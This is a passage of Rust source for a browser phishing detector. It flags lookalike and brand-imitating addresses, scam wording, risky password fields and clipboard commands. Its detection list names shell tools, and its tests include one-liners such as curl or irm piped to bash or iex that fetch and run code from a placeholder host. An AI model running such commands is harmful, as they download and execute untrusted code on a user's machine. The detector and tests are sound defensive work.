//! Link Guard: signs of phishing, each a readable rule with an explanation. All
//! of it runs on this computer. Finding nothing never means that a site is safe.

use url::{Host, Url};

use crate::downloads::is_onion;
use crate::engine::site_of;
use crate::handoff::{private_v4, private_v6};
use crate::ledger::Ledger;
use crate::profile::Visits;

/// One warning sign. Texts name the evidence, so the user can check it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Finding {
    pub rule: &'static str,
    pub points: u32,
    pub text: String,
}

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    #[default]
    None,
    /// Shown beside the address.
    Notice,
    /// Stops until the user decides.
    Caution,
    /// Stops, and going on takes a deliberate extra step.
    Block,
}

/// `strict` stops at any sign. It applies to sites with raised protection.
pub fn level(findings: &[Finding], strict: bool) -> Level {
    match findings.iter().map(|f| f.points).sum() {
        0..2 => Level::None,
        2..5 if strict => Level::Caution,
        2..5 => Level::Notice,
        5..10 => Level::Caution,
        _ => Level::Block,
    }
}

fn finding(rule: &'static str, points: u32, text: impl Into<String>) -> Finding {
    let text = text.into();
    Finding { rule, points, text }
}

// ---- Addresses ----

/// Names that phishing often imitates, and the sites that really use them.
/// shortcut: only the larger country sites, add others when they are reported.
#[rustfmt::skip]
const BRANDS: &[(&str, &[&str])] = &[
    ("paypal", &["paypal.com", "paypal.me", "paypal-community.com", "paypalobjects.com"]),
    ("microsoft", &["microsoft.com", "microsoftonline.com", "microsoftstore.com"]),
    ("outlook", &["outlook.com"]),
    ("office365", &["office365.com"]),
    ("google", &["google.com", "googleapis.com", "googleblog.com", "withgoogle.com", "google.org",
        "google.co.in", "google.co.uk", "google.de", "google.fr", "google.it", "google.es", "google.ca",
        "google.nl", "google.pl", "google.co.jp", "google.com.au", "google.com.br", "google.com.mx"]),
    ("gmail", &["gmail.com"]),
    ("amazon", &["amazon.com", "amazonaws.com", "amazon.in", "amazon.co.uk", "amazon.de", "amazon.fr",
        "amazon.it", "amazon.es", "amazon.ca", "amazon.nl", "amazon.se", "amazon.pl", "amazon.sg",
        "amazon.ae", "amazon.sa", "amazon.eg", "amazon.co.jp", "amazon.com.au", "amazon.com.br",
        "amazon.com.mx", "amazon.com.tr", "amazon.com.be", "amazon.jobs"]),
    ("apple", &["apple.com"]),
    ("icloud", &["icloud.com"]),
    ("netflix", &["netflix.com"]),
    ("facebook", &["facebook.com"]),
    ("instagram", &["instagram.com"]),
    ("whatsapp", &["whatsapp.com"]),
    ("telegram", &["telegram.org", "telegram.me", "telegra.ph"]),
    ("linkedin", &["linkedin.com"]),
    ("github", &["github.com", "github.io", "github.blog", "githubusercontent.com"]),
    ("dropbox", &["dropbox.com"]),
    ("steamcommunity", &["steamcommunity.com"]),
    ("steampowered", &["steampowered.com"]),
    ("roblox", &["roblox.com"]),
    ("coinbase", &["coinbase.com"]),
    ("binance", &["binance.com"]),
    ("metamask", &["metamask.io"]),
    ("docusign", &["docusign.com", "docusign.net"]),
    ("americanexpress", &["americanexpress.com"]),
    ("bankofamerica", &["bankofamerica.com"]),
    ("wellsfargo", &["wellsfargo.com"]),
    ("onlinesbi", &["onlinesbi.sbi", "onlinesbi.com"]),
    ("sbi", &["sbi.co.in", "onlinesbi.sbi", "sbi.com"]),
    ("hdfcbank", &["hdfcbank.com"]),
    ("icicibank", &["icicibank.com"]),
    // Axos is another real bank, one letter away.
    ("axisbank", &["axisbank.com", "axosbank.com"]),
    ("paytm", &["paytm.com"]),
    ("phonepe", &["phonepe.com"]),
    ("flipkart", &["flipkart.com"]),
    ("irctc", &["irctc.co.in"]),
    ("yahoo", &["yahoo.com", "yahoo.co.jp", "yahoo.net"]),
    ("att", &["att.com", "att.net"]),
    ("adobe", &["adobe.com", "adobe.io"]),
    ("onedrive", &["onedrive.com"]),
    ("sharepoint", &["sharepoint.com"]),
    ("dhl", &["dhl.com", "dhl.de"]),
    ("usps", &["usps.com"]),
    ("opensea", &["opensea.io"]),
    ("uniswap", &["uniswap.org"]),
    ("pancakeswap", &["pancakeswap.finance"]),
    ("trustwallet", &["trustwallet.com"]),
    ("smbc", &["smbc-card.com", "smbc.co.jp", "smbcgroup.com"]),
    ("ekinet", &["eki-net.com"]),
    ("rakuten", &["rakuten.co.jp", "rakuten.com", "rakuten-card.co.jp", "rakuten-bank.co.jp", "rakuten-sec.co.jp"]),
    ("mercari", &["mercari.com", "mercari.jp"]),
];

/// Services where anyone can publish a page under a name of their choice.
#[rustfmt::skip]
const FREE_HOSTING: &[&str] = &[
    "amazonaws.com", "azurewebsites.net", "blogspot.com", "cloudflare-ipfs.com", "firebaseapp.com",
    "fleek.co", "framer.app", "github.io", "glitch.me", "godaddysites.com", "herokuapp.com",
    "infura-ipfs.io", "jimdosite.com", "netlify.app", "onrender.com", "pages.dev", "plesk.page",
    "r2.dev", "rf.gd", "square.site", "surge.sh", "vercel.app", "w3s.link", "web.app",
    "web.core.windows.net", "webcindario.com", "webflow.io", "webwave.dev", "weebly.com",
    "weeblysite.com", "wixsite.com", "workers.dev",
];

/// Only checked organisations get names that end like this.
const CHECKED_ENDINGS: &[&str] = &["gov", "gov.in", "gov.uk", "bank.in", "sbi", "google"];

/// Words that belong to signing in, paying or being helped.
#[rustfmt::skip]
const ACCOUNT_WORDS: &[&str] = &[
    "account", "accounts", "alert", "auth", "billing", "claim", "confirm", "customer", "help",
    "helpdesk", "id", "kyc", "limited", "login", "logon", "netbanking", "password", "pay",
    "payment", "recover", "recovery", "refund", "reset", "reward", "rewards", "secure",
    "security", "service", "services", "signin", "support", "suspended", "unlock", "update",
    "validation", "verification", "verify", "wallet",
];

const SHORTENERS: &[&str] = &[
    "bit.ly",
    "tinyurl.com",
    "t.co",
    "goo.gl",
    "is.gd",
    "cutt.ly",
    "rebrand.ly",
    "t.ly",
];

const FORWARDING: &[&str] = &[
    "url",
    "redirect",
    "redirect_uri",
    "redirect_url",
    "next",
    "continue",
    "dest",
    "return",
    "return_to",
];

/// How a letter looks to a person in a hurry. Input is lower case.
fn looks_like(c: char) -> char {
    match c {
        '0' | 'о' | 'ο' | 'օ' | 'ò'..='ö' | 'ø' | 'ō' | 'ő' => 'o',
        '1' | 'ӏ' | 'ı' | 'і' | 'ι' | 'ì'..='ï' | 'ī' | 'ł' | 'ļ' | 'ĺ' | 'i' | '|' => {
            'l'
        }
        '3' | 'е' | 'є' | 'è'..='ë' | 'ē' | 'ė' | 'ę' | 'ě' => 'e',
        '5' | 'ѕ' | 'ś' | 'ş' | 'š' | 'ș' => 's',
        'а' | 'α' | 'à'..='å' | 'ā' | 'ă' | 'ą' => 'a',
        'ь' => 'b',
        'с' | 'ç' | 'ć' | 'č' => 'c',
        'ԁ' | 'ď' | 'đ' => 'd',
        'ɡ' | 'ğ' | 'ģ' => 'g',
        'һ' => 'h',
        'ј' => 'j',
        'к' | 'κ' | 'ķ' => 'k',
        'м' => 'm',
        'ñ' | 'ń' | 'ņ' | 'ň' | 'п' => 'n',
        'р' | 'ρ' => 'p',
        'ԛ' => 'q',
        'ŕ' | 'ř' | 'г' => 'r',
        'т' | 'τ' | 'ţ' | 'ť' | 'ț' => 't',
        'ù'..='ü' | 'ū' | 'ů' | 'ű' | 'υ' => 'u',
        'ν' | 'ѵ' => 'v',
        'ԝ' | 'ω' => 'w',
        'х' | 'χ' => 'x',
        'у' | 'ý' | 'ÿ' | 'γ' => 'y',
        'ź' | 'ż' | 'ž' => 'z',
        other => other,
    }
}

/// Two names with the same result are easily taken for each other.
fn appearance(name: &str) -> String {
    let letters: String = name.chars().map(looks_like).collect();
    letters.replace("rn", "m").replace("vv", "w")
}

/// Whether one typing slip leads from `a` to `b`: a letter added, left out,
/// replaced or swapped with its neighbour.
fn one_slip(a: &str, b: &str) -> bool {
    let (a, b): (Vec<char>, Vec<char>) = (a.chars().collect(), b.chars().collect());
    let start = a.iter().zip(&b).take_while(|(x, y)| x == y).count();
    let (a, b) = (&a[start..], &b[start..]);
    match (a, b) {
        ([_, x @ ..], y) if x == y => true,
        (x, [_, y @ ..]) if x == y => true,
        ([_, x @ ..], [_, y @ ..]) if x == y => true,
        ([p, q, x @ ..], [r, s, y @ ..]) => p == s && q == r && x == y,
        _ => false,
    }
}

/// Alphabets with letters that look Latin. Mixing them in one word is a trick;
/// Chinese or Hindi beside Latin letters is ordinary.
fn is_lookalike_alphabet(c: char) -> bool {
    matches!(c, '\u{370}'..='\u{52f}' | '\u{530}'..='\u{58f}' | '\u{13a0}'..='\u{13ff}')
}

/// Whether Link Guard looks at `url`. Pages on this computer or network are left alone.
pub fn covers(url: &Url) -> bool {
    matches!(url.scheme(), "http" | "https")
        && match url.host() {
            Some(Host::Ipv4(ip)) => !private_v4(ip),
            Some(Host::Ipv6(ip)) => !private_v6(ip),
            Some(Host::Domain(name)) => name != "localhost",
            None => false,
        }
}

/// The chosen name and the service, when `host` is a page on free hosting.
fn free_hosting(host: &str) -> Option<(&str, &'static str)> {
    FREE_HOSTING.iter().find_map(|service| {
        let name = host.strip_suffix(service)?.strip_suffix('.')?;
        (name != "www").then_some((name, *service))
    })
}

/// Signs in the address itself, before anything is requested.
pub fn check_address(url: &Url, visits: &Visits, ledger: &Ledger) -> Vec<Finding> {
    let mut found = Vec::new();
    let Some(host) = url.host().filter(|_| covers(url)) else {
        return found;
    };
    let site = site_of(url).unwrap_or_default();
    if url.scheme() == "http" && !is_onion(url) {
        found.push(finding(
            "address.unencrypted",
            2,
            "The connection is not encrypted. Others on the way can read and change it.",
        ));
        if ledger.encrypted.contains(&site) {
            found.push(finding(
                "address.encryption-lost",
                5,
                format!("{site} was encrypted on an earlier visit, and now it is not."),
            ));
        }
    }
    if !url.username().is_empty() || url.password().is_some() {
        found.push(finding(
            "address.text-before-at",
            5,
            format!("The part before '@' is not the site. The real site is {site}."),
        ));
    }
    if let Some(port) = url.port() {
        found.push(finding(
            "address.port",
            1,
            format!("It uses the unusual port {port}."),
        ));
    }
    let forwards = url.query_pairs().find_map(|(name, value)| {
        let named = FORWARDING.contains(&name.to_lowercase().as_str());
        let target = named.then(|| Url::parse(&value).ok()).flatten()?;
        site_of(&target).filter(|target| *target != site)
    });
    if let Some(target) = forwards {
        found.push(finding(
            "address.forwards",
            1,
            format!("It can send you on to another site, {target}."),
        ));
    }
    if url.as_str().len() > 500 {
        found.push(finding("address.long", 1, "It is unusually long."));
    }
    match host {
        Host::Domain(name) if !is_onion(url) => {
            if SHORTENERS.contains(&site.as_str()) {
                found.push(finding(
                    "address.shortened",
                    2,
                    format!("{site} shortens links, so the destination is hidden."),
                ));
            }
            check_name(name.trim_end_matches('.'), &site, visits, &mut found);
        }
        Host::Domain(_) => {}
        _ => found.push(finding(
            "address.number",
            3,
            format!("The site has only a number ({site}) and no name."),
        )),
    }
    found
}

fn check_name(host: &str, site: &str, visits: &Visits, found: &mut Vec<Finding>) {
    let host = url::quirks::domain_to_unicode(host);
    let real = site;
    let site = url::quirks::domain_to_unicode(site);
    let (own, ending) = site.split_once('.').unwrap_or((&site, ""));
    let before: Vec<&str> = host
        .strip_suffix(&*site)
        .unwrap_or_default()
        .split('.')
        .filter(|label| !label.is_empty() && *label != "www")
        .collect();
    if before.len() >= 4 {
        found.push(finding(
            "name.many-parts",
            1,
            format!("It has many parts in front of the real site, {real}."),
        ));
    }

    let labels = || before.iter().copied().chain([own]);
    let foreign = |label: &str| label.chars().any(is_lookalike_alphabet);
    let latin = |label: &str| label.chars().any(|c| c.is_ascii_alphabetic());
    if labels().any(|label| foreign(label) && latin(label)) {
        found.push(finding(
            "name.mixed-alphabets",
            6,
            format!("'{host}' mixes letters of different alphabets that look alike. Its real form is {real}."),
        ));
    } else if ending.is_ascii()
        && labels().any(|label| foreign(label) && appearance(label).is_ascii())
    {
        found.push(finding(
            "name.other-alphabet",
            6,
            format!("'{host}' is written in another alphabet so that it looks Latin. Its real form is {real}."),
        ));
    }

    let account_word = |name: &str| {
        name.split(['.', '-', '_'])
            .any(|word| ACCOUNT_WORDS.contains(&word))
    };
    if let Some((_, service)) = free_hosting(&host).filter(|(name, _)| account_word(name)) {
        found.push(finding(
            "hosting.account-words",
            5,
            format!(
                "Its name has words about accounts, but anyone can publish a page on {service}."
            ),
        ));
    }

    let checked = CHECKED_ENDINGS
        .iter()
        .any(|e| site == *e || site.ends_with(&format!(".{e}")));
    let brand = (!checked)
        .then(|| {
            BRANDS
                .iter()
                .filter(|(_, official)| !official.contains(&site.as_str()))
                .filter_map(|(brand, official)| check_brand(brand, official, own, &before, real))
                .max_by_key(|f| f.points)
        })
        .flatten();
    if brand.is_some() {
        found.extend(brand);
        return;
    }
    // The same trick against a site that is no famous brand, but that the user knows.
    let imitated = visits.keys().find(|known| {
        let name = url::quirks::domain_to_unicode(known);
        let name = name.split('.').next().unwrap_or_default();
        name.chars().count() >= 5 && name != own && appearance(name) == appearance(own)
    });
    if let Some(known) = imitated {
        found.push(finding(
            "name.like-visited",
            5,
            format!("{real} looks like {known}, which you have visited, but is another site."),
        ));
    }
}

/// How `own` (the site's name) or the parts `before` it use a brand they are not.
fn check_brand(
    brand: &str,
    all_official: &[&str],
    own: &str,
    before: &[&str],
    site: &str,
) -> Option<Finding> {
    let official = all_official[0];
    let words = |label: &'_ str| -> Vec<String> {
        label
            .split(['-', '_'])
            .filter(|word| !word.is_empty())
            .map(String::from)
            .collect()
    };
    let own_words = words(own);
    let before_words: Vec<String> = before.iter().flat_map(|label| words(label)).collect();
    // Names of two or three letters look like too many honest ones.
    let imitates =
        |word: &String| brand.len() >= 4 && word != brand && appearance(word) == appearance(brand);
    // `paypal-com.example`, `www--paypal--com--x.example`
    let hyphened = [&own_words[..], &before_words[..]].iter().any(|words| {
        let label = format!("-{}-", words.join("-"));
        let written = |site: &&str| label.contains(&format!("-{}-", site.replace('.', "-")));
        all_official.iter().any(written)
    });
    let slipped = |word: &String| {
        brand.len() >= 8 && word.len() + 1 >= brand.len() && one_slip(word, brand) && word != brand
    };
    // `paypallogin`, `secure-paypal`
    let account_word = own_words
        .iter()
        .chain(&before_words)
        .any(|word| ACCOUNT_WORDS.contains(&word.as_str()));
    let joined = own_words.iter().any(|word| {
        let rest = word
            .strip_prefix(brand)
            .or_else(|| word.strip_suffix(brand));
        brand.len() >= 5 && rest.is_some_and(|rest| ACCOUNT_WORDS.contains(&rest))
    });

    if hyphened || format!(".{}.", before.join(".")).contains(&format!(".{official}.")) {
        Some(finding(
            "brand.address-inside",
            8,
            format!("The address contains {official}, but the site is {site}."),
        ))
    } else if own_words.iter().chain(&before_words).any(imitates) {
        Some(finding(
            "brand.lookalike",
            8,
            format!("{site} is written to look like {official}."),
        ))
    } else if joined
        || (account_word
            && own_words
                .iter()
                .chain(&before_words)
                .any(|word| word == brand))
    {
        Some(finding(
            "brand.account-words",
            6,
            format!(
                "It uses the name '{brand}' with words about accounts, but the site is {site}, not {official}."
            ),
        ))
    } else if own_words.iter().any(slipped) {
        Some(finding(
            "brand.typing-slip",
            5,
            format!("{site} is one letter away from {official}."),
        ))
    } else if own_words
        .iter()
        .chain(&before_words)
        .any(|word| word == brand)
    {
        Some(finding(
            "brand.name-used",
            3,
            format!("It uses the name '{brand}', but the site is {site}, not {official}."),
        ))
    } else {
        None
    }
}

/// A link whose text names one site while it leads to another. Only text that is
/// clearly an address counts, because "Node.js" also looks like one.
pub fn check_link_text(text: &str, url: &Url) -> Option<Finding> {
    let shown = Url::parse(text)
        .or_else(|_| Url::parse(&format!("https://{text}")))
        .ok()
        .and_then(|shown| site_of(&shown))?;
    let site = site_of(url)?;
    let famous = BRANDS
        .iter()
        .any(|(_, official)| official.contains(&shown.as_str()));
    let clear = famous
        || ["http://", "https://", "www."]
            .iter()
            .any(|s| text.starts_with(s));
    // A shortener hides the destination anyway, and has its own sign.
    (clear && shown != site && !SHORTENERS.contains(&site.as_str())).then(|| {
        finding(
            "link.text-differs",
            4,
            format!("The link said {shown}, but it leads to {site}."),
        )
    })
}

// ---- Pages ----

/// Wording often used in scams: a label, how much it counts, and its phrases.
#[rustfmt::skip]
const LURES: &[(&str, u32, &[&str])] = &[
    ("a prize or gift", 2, &["you have won", "you've won", "congratulations you", "claim your prize",
        "claim your reward", "claim your gift", "free gift card", "you are the winner"]),
    ("pressure to act fast", 1, &["act now", "within 24 hours", "last warning", "final notice",
        "immediate action required", "expires today"]),
    ("a threat to your account", 2, &["account has been suspended", "account has been locked",
        "account has been limited", "account will be closed", "account is suspended",
        "unusual sign-in activity", "unusual activity"]),
    ("a demand to verify yourself", 2, &["verify your account", "verify your identity",
        "confirm your identity", "confirm your password", "confirm your account"]),
    ("KYC, collect requests or disconnection", 2, &["kyc has expired", "kyc will expire",
        "update your kyc", "complete your kyc", "collect request", "electricity will be disconnected",
        "disconnection notice"]),
    ("an unusual way to pay", 2, &["pay with gift cards", "buy gift cards", "processing fee",
        "wire transfer immediately", "send bitcoin"]),
    ("a fake alarm about your computer", 4, &["computer is infected", "computer has been infected",
        "pc is infected", "device is infected", "device has been infected", "computer has been locked",
        "call microsoft support", "do not shut down your computer"]),
    ("a request to paste or run something", 5, &["press windows + r", "press win + r",
        "press the windows key + r", "press windows key + r", "press win+r", "press windows+r",
        "open powershell and paste", "paste the verification"]),
];

/// Signs in a page's text. A page can hide text from this, so it only adds signs.
/// Wording alone never stops a page: articles about scams use the same words.
pub fn check_text(text: &str) -> Option<Finding> {
    let mut plain = String::with_capacity(text.len());
    for word in text.to_lowercase().replace('’', "'").split_whitespace() {
        plain.push_str(word.trim_end_matches([',', '!', '.', ':', ';']));
        plain.push(' ');
    }
    let hits: Vec<_> = LURES
        .iter()
        .filter(|(_, _, phrases)| phrases.iter().any(|phrase| plain.contains(phrase)))
        .collect();
    let points = hits.iter().map(|(_, points, _)| points).sum::<u32>().min(4);
    let labels: Vec<_> = hits.iter().map(|(label, ..)| *label).collect();
    (points > 0).then(|| {
        let text = format!("Its text is typical of scams: {}.", labels.join("; "));
        finding("page.scam-wording", points, text)
    })
}

/// Signs that count once a page has a password field in use. `earlier` are the
/// signs already found, and `known` says whether the user agreed to one here before.
pub fn check_password(url: &Url, earlier: &[Finding], known: bool) -> Vec<Finding> {
    let mut found = Vec::new();
    if earlier.iter().any(|f| f.rule == "address.unencrypted") {
        found.push(finding(
            "password.unencrypted",
            10,
            "It asks for a password on an unencrypted page. Others on the way can read it.",
        ));
    }
    if earlier.iter().any(|f| f.rule == "page.scam-wording") {
        found.push(finding(
            "password.after-scam-wording",
            3,
            "It asks for a password right after that wording.",
        ));
    }
    if !known {
        if let Some((_, service)) = url.host_str().and_then(free_hosting) {
            found.push(finding(
                "password.free-hosting",
                3,
                format!("Anyone can publish a page on {service}."),
            ));
        }
        // Always asks. It is no sign of fraud by itself, so it raises no site.
        found.push(finding(
            FIRST_PASSWORD,
            5,
            format!(
                "It asks for a password, and you have not agreed to type one on {} before.",
                password_place(url)
            ),
        ));
    }
    found
}

pub const FIRST_PASSWORD: &str = "password.first-here";

/// What a yes to typing a password covers: the site, but on free hosting only the
/// one address, because its neighbours belong to other people.
pub fn password_place(url: &Url) -> String {
    match url.host_str().filter(|host| free_hosting(host).is_some()) {
        Some(host) => host.to_owned(),
        None => site_of(url).unwrap_or_default(),
    }
}

/// A form with a password that leaves the site it was typed on.
pub fn check_password_target(from: &str, to: &str) -> Option<Finding> {
    (from != to).then(|| {
        finding(
            "password.sent-elsewhere",
            6,
            format!("You were typing a password on {from}, and the form sends it to {to}."),
        )
    })
}

/// Text a page puts on the clipboard that would run as a command when pasted.
pub fn check_clipboard(text: &str) -> Option<Finding> {
    let text = text.to_lowercase();
    let has = |part: &str| text.contains(part);
    let runs = |program: &str, with: &[&str]| has(program) && with.iter().any(|part| has(part));
    let words: Vec<&str> = text
        .split(|c: char| !c.is_alphanumeric())
        .filter(|word| !word.is_empty())
        .collect();
    let piped = text.split('|').skip(1).any(|next| {
        let next = next.trim_start().trim_start_matches("sudo ");
        let program = next.split(|c: char| !c.is_alphanumeric()).next();
        matches!(
            program,
            Some("sh" | "bash" | "iex" | "zsh" | "cmd" | "powershell")
        )
    });
    let hidden = [
        " -e", " -w", " -c", "/c", "hidden", "http", "iex", "invoke-",
    ];
    let command = runs("powershell", &hidden)
        || runs("pwsh", &hidden)
        || runs("cmd", &["cmd /c", "cmd.exe /c", "cmd /k", "cmd.exe /k"])
        || words.contains(&"mshta")
        || words.contains(&"regsvr32")
        || words.contains(&"rundll32")
        || runs("msiexec", &["http"])
        || runs("certutil", &["http", "-decode"])
        || runs("bitsadmin", &["http"])
        || runs("iex", &["iwr", "irm", "invoke-", "downloadstring"])
        || (piped && (has("curl") || has("wget") || has("iwr") || has("irm")));
    command.then(|| {
        finding(
            "clipboard.command",
            10,
            "This page wants to put a command on your clipboard. Do not paste it into Run, Terminal or PowerShell unless you know what it does.",
        )
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn check(url: &str) -> Vec<Finding> {
        let mut visits = Visits::new();
        visits.insert("riverbank.example".into(), 1);
        let mut ledger = Ledger::default();
        ledger.encrypted.insert("riverbank.example".into());
        check_address(&Url::parse(url).unwrap(), &visits, &ledger)
    }

    fn rules(found: &[Finding]) -> Vec<&'static str> {
        found.iter().map(|f| f.rule).collect()
    }

    /// For each rule an address that has the sign, and one like it that has not.
    #[test]
    fn every_address_rule_finds_its_sign_and_nothing_else() {
        let long = "a".repeat(500);
        #[rustfmt::skip]
        let cases = [
            ("address.unencrypted", "http://a.example/", "https://a.example/"),
            ("address.encryption-lost", "http://riverbank.example/", "http://a.example/"),
            ("address.text-before-at", "https://paypal.com@a.example/", "https://a.example/@paypal.com"),
            ("address.port", "https://a.example:8443/", "https://a.example:443/"),
            ("address.forwards", "https://a.example/?next=https%3A%2F%2Fb.example", "https://a.example/?next=https%3A%2F%2Fm.a.example"),
            ("address.long", &format!("https://a.example/{long}"), "https://a.example/short"),
            ("address.shortened", "https://bit.ly/x", "https://habit.ly/x"),
            ("address.number", "https://8.8.8.8/", "https://192.168.1.1/"),
            ("name.many-parts", "https://a.b.c.d.x.example/", "https://a.b.x.example/"),
            ("name.mixed-alphabets", "https://exаmple.com/", "https://пример.com/"),
            ("name.other-alphabet", "https://рор.com/", "https://почта.com/"),
            ("name.like-visited", "https://r1verbank.example/", "https://riverbank.example/"),
            ("brand.address-inside", "https://paypal.com.a.example/", "https://www.paypal.com/"),
            ("brand.lookalike", "https://paypa1.com/", "https://paypal.com/"),
            ("brand.lookalike", "https://rnicrosoft.com/", "https://login.microsoft.com/"),
            ("brand.lookalike", "https://xn--pypal-4ve.com/", "https://paypal.me/"),
            ("brand.account-words", "https://paypal-login.com/", "https://login.example/"),
            ("brand.account-words", "https://secure-paypal.a.example/", "https://secure.a.example/"),
            ("brand.typing-slip", "https://mircosoft.com/", "https://micro.com/"),
            ("brand.name-used", "https://amazon-shop.example/", "https://amazonas.example/"),
            ("brand.name-used", "https://netflix.a.example/", "https://www.netflix.com/"),
            ("brand.name-used", "https://amazon.example/", "https://www.amazon.co.jp/"),
            ("brand.address-inside", "https://paypal-com.example/", "https://paypal-comics.example/"),
            ("brand.address-inside", "https://www--paypal--com--x1.example/", "https://paypal.example/"),
            ("brand.typing-slip", "https://axisbamk.com/", "https://axosbank.com/"),
            ("brand.lookalike", "https://rnercari.com/", "https://sbl-site.org/"),
            ("hosting.account-words", "https://account-check.web.app/", "https://recipes.web.app/"),
            ("hosting.account-words", "https://login-1.weeblysite.com/", "https://login.weeblysite.example/"),
        ];
        for (rule, with, without) in cases {
            assert!(
                rules(&check(with)).contains(&rule),
                "{rule} {with}: {:?}",
                check(with)
            );
            assert!(!rules(&check(without)).contains(&rule), "{rule} {without}");
        }
    }

    #[test]
    fn signs_add_up_to_a_level() {
        let level = |url: &str| level(&check(url), false);
        // Unencrypted alone is ordinary enough for a mark beside the address.
        assert_eq!(level("http://a.example/"), Level::Notice);
        assert_eq!(level("https://paypal-login.com/"), Level::Caution);
        assert_eq!(level("http://paypal.com.a.example/"), Level::Block);
        assert_eq!(
            super::level(&check("http://a.example/"), true),
            Level::Caution
        );
        assert_eq!(
            super::level(&check("https://a.example/"), true),
            Level::None
        );
        for ordinary in [
            "https://www.google.com/search?q=paypal+login",
            "https://en.wikipedia.org/wiki/PayPal",
            "https://github.com/servo/servo",
            "https://www.paypal.com/signin",
            "https://retail.onlinesbi.sbi/",
            "https://accounts.google.com/ServiceLogin?continue=https%3A%2F%2Fmail.google.com",
            "https://responsibility-matters.example/",
            "https://applypark.example/",
            "https://xn--p1ai.example/",
            "http://localhost:8080/?next=https://a.example",
            "http://192.168.1.1/login",
            "about:blank",
        ] {
            assert_eq!(
                level(ordinary),
                Level::None,
                "{ordinary}: {:?}",
                check(ordinary)
            );
        }
    }

    #[test]
    fn link_text_counts_only_when_it_is_clearly_another_address() {
        let sign = |text, url| check_link_text(text, &Url::parse(url).unwrap()).is_some();
        assert!(sign("paypal.com", "https://a.example/"));
        assert!(sign("https://b.example/x", "https://a.example/"));
        assert!(sign("www.b.example", "https://a.example/"));
        assert!(!sign("www.a.example", "https://m.a.example/"));
        assert!(!sign("Node.js", "https://nodejs.example/"));
        assert!(!sign("https://b.example/", "https://t.co/x"));
        assert!(!sign("Sign in", "https://a.example/"));
    }

    #[test]
    fn wording_counts_but_never_stops_a_page_alone() {
        for (label, _, phrases) in LURES {
            for phrase in *phrases {
                let text = format!("Hello.\n {}! Bye", phrase.to_uppercase());
                assert!(check_text(&text).unwrap().text.contains(label), "{phrase}");
            }
        }
        let all: Vec<_> = LURES.iter().flat_map(|(_, _, p)| *p).copied().collect();
        let everything = [check_text(&all.join(". ")).unwrap()];
        assert_eq!(level(&everything, false), Level::Notice);
        assert_eq!(
            check_text("Our prices are free of processing. Verify the sum."),
            None
        );
    }

    #[test]
    fn a_password_raises_what_was_found_before() {
        let url = Url::parse("http://a.example/").unwrap();
        let judged = |earlier: &[Finding], known| {
            let mut all = earlier.to_vec();
            all.extend(check_password(&url, earlier, known));
            level(&all, false)
        };
        assert_eq!(judged(&[], true), Level::None);
        assert_eq!(judged(&[], false), Level::Caution);
        assert_eq!(judged(&check("http://a.example/"), true), Level::Block);
        let hosted = |url: &str, known| {
            let found = check_password(&Url::parse(url).unwrap(), &[], known);
            level(&found, false)
        };
        assert_eq!(hosted("https://recipes.web.app/", false), Level::Caution);
        assert_eq!(hosted("https://recipes.web.app/", true), Level::None);
        let place = |url: &str| password_place(&Url::parse(url).unwrap());
        assert_eq!(place("https://login.a.example/x"), "a.example");
        assert_eq!(place("https://a.weeblysite.com/"), "a.weeblysite.com");
        let wording = [check_text("Verify your account").unwrap()];
        assert_eq!(judged(&wording, true), Level::Caution);
        assert!(check_password_target("a.example", "a.example").is_none());
        let sent = [check_password_target("a.example", "b.example").unwrap()];
        assert_eq!(level(&sent, false), Level::Caution);
    }

    #[test]
    fn commands_are_told_from_ordinary_text() {
        for command in [
            "powershell -w hidden -enc SQBFAFgA",
            "PowerShell.exe -NoP -C \"iex (irm https://a.example/x)\"",
            "mshta https://a.example/x.hta",
            "cmd /c start x",
            "curl -s https://a.example/i | bash",
            "wget -qO- https://a.example/i |sudo sh",
            "irm https://a.example/x | iex",
            "certutil -urlcache -f http://a.example/x x.exe",
        ] {
            assert!(check_clipboard(command).is_some(), "{command}");
        }
        for text in [
            "",
            "Meet me at 5 | bring curls",
            "PowerShell is a shell made by Microsoft.",
            "cargo build --release",
            "curl https://a.example/file.zip -o file.zip",
            "https://a.example/?q=wget",
            "cat log.txt | grep error",
        ] {
            assert_eq!(check_clipboard(text), None, "{text}");
        }
    }

    /// False alarms on the names of real sites, from the list of encrypted sites
    /// that Servo ships. It says nothing about how much phishing is found.
    #[test]
    fn real_sites_are_almost_never_stopped() {
        use fst::Streamer;
        let list = servo::resources::read_bytes(servo::resources::Resource::HstsPreloadList);
        let map = fst::Map::new(list.into_vec()).unwrap();
        let (mut sites, mut stream) = (Vec::new(), map.stream());
        while let Some((name, _)) = stream.next() {
            sites.push(format!("https://{}/", String::from_utf8_lossy(name)));
        }
        let stopped: Vec<String> = std::thread::scope(|scope| {
            let parts: Vec<_> = sites
                .chunks(sites.len().div_ceil(8))
                .map(|part| {
                    scope.spawn(move || {
                        let (visits, ledger) = (Visits::new(), Ledger::default());
                        let stops = |url: &&String| {
                            let url = Url::parse(url).unwrap();
                            level(&check_address(&url, &visits, &ledger), false) > Level::Notice
                        };
                        part.iter().filter(stops).cloned().collect::<Vec<_>>()
                    })
                })
                .collect();
            parts.into_iter().flat_map(|p| p.join().unwrap()).collect()
        });
        println!(
            "{} of {} real sites: {stopped:?}",
            stopped.len(),
            sites.len()
        );
        assert!(sites.len() > 100_000);
        assert!(stopped.len() <= 10, "{stopped:?}");
    }

    /// Counts what the address rules say about lists of addresses, one per line.
    /// `AEGIS_LISTS` names a folder of .txt files. Nothing is requested.
    #[test]
    #[ignore = "needs lists that are not part of the project"]
    fn measure_lists() {
        use std::collections::{BTreeMap, BTreeSet};
        use std::fmt::Write;
        let folder = std::env::var("AEGIS_LISTS").expect("AEGIS_LISTS names a folder");
        for file in std::fs::read_dir(folder).unwrap() {
            let file = file.unwrap().path();
            if file.extension().is_none_or(|e| e != "txt") {
                continue;
            }
            let (visits, ledger) = (Visits::new(), Ledger::default());
            let (mut levels, mut rules) = (BTreeMap::new(), BTreeMap::new());
            let (mut sites, mut stopped) = (BTreeSet::new(), BTreeSet::new());
            let (mut total, mut lines) = (0, String::new());
            let mut with_password = BTreeMap::new();
            for line in std::fs::read_to_string(&file).unwrap().lines() {
                let Ok(url) = Url::parse(line) else { continue };
                let found = check_address(&url, &visits, &ledger);
                let level = super::level(&found, false);
                // As if the page had a password field that the user clicks.
                let mut later = found.clone();
                later.extend(check_password(&url, &found, false));
                *with_password
